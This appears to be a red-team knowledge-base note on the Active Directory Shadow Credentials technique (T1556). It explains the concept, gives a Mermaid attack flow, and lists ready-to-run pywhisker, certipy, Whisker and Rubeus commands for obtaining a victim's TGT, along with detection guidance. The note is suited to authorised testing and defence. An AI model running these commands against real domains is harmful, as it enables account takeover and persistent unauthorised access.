---
note_id: AD-4B-06
title: "Shadow Credentials attack"
type: technique
phase: privesc
mitre: [T1556]
impact_tier: standard
state_modifying: true
tools: [whisker, pywhisker, certipy, pkinittools]
canvas_node_id: 4ea8400c5621
tags: [active-directory, technique, phase/privesc, mitre/T1556, state-modifying]
---

# Shadow Credentials attack

> [!warning] Operational Safety (State-Modifying)
> This technique modifies Active Directory state (ACLs, attributes, objects, or templates). Snapshot or record the original state before execution and restore it immediately after verification.

**MITRE:** `T1556`  |  **Phase:** `privesc`  |  **Tools:** `whisker`, `pywhisker`, `certipy`, `pkinittools`
> **Detection:** 5136 on msDS-KeyCredentialLink.

---

### Affected object / attribute
**`msDS-KeyCredentialLink`** on a user or computer.

### Concept (deep)
Write the attribute → inject your **public key** → target performs **PKINIT** with your key → you get the target’s TGT. No password needed. **Survives password resets** until the key is explicitly removed.

### Attack flow (Mermaid)
```mermaid
sequenceDiagram
    participant A as attacker
    participant DC
    A->>DC: write msDS-KeyCredentialLink (target)
    A->>DC: PKINIT with attacker key as target
    DC-->>A: TGT for target
```

### Exhaustive commands
```bash
# ── pyWhisker ────────────────────────────────────────────────────────
python3 pywhisker.py -d corp.local -u attacker -p 'Passw0rd!' \
  --target victim --action add

# ── Authenticate with the certificate ───────────────────────────────
certipy auth -pfx victim.pfx -dc-ip 10.10.10.5

# ── Whisker (Windows) ────────────────────────────────────────────────
Whisker.exe add /target:VICTIM$

# ── Rubeus with the certificate ─────────────────────────────────────
Rubeus.exe asktgt /user:VICTIM$ /certificate:victim.pfx /password:pass /ptt
```

### Detection
**5136** on `msDS-KeyCredentialLink`; **PKINIT** within 5 minutes of the key write; alert on key additions by non-helpdesk.

---

## Connections
- **Parent MOC:** [[04b - Delegation, Kerberos & Machine Quota]]
- **Related Concepts:** [[Resource-Based Constrained Delegation (RBCD)]], [[MachineAccountQuota abuse]], [[ADCS ESC1]]
- **Tools Used:** [[Whisker]], [[pywhisker]], [[Certipy]], [[PKINITtools]]
- **Visual Map:** [[AD.canvas]]
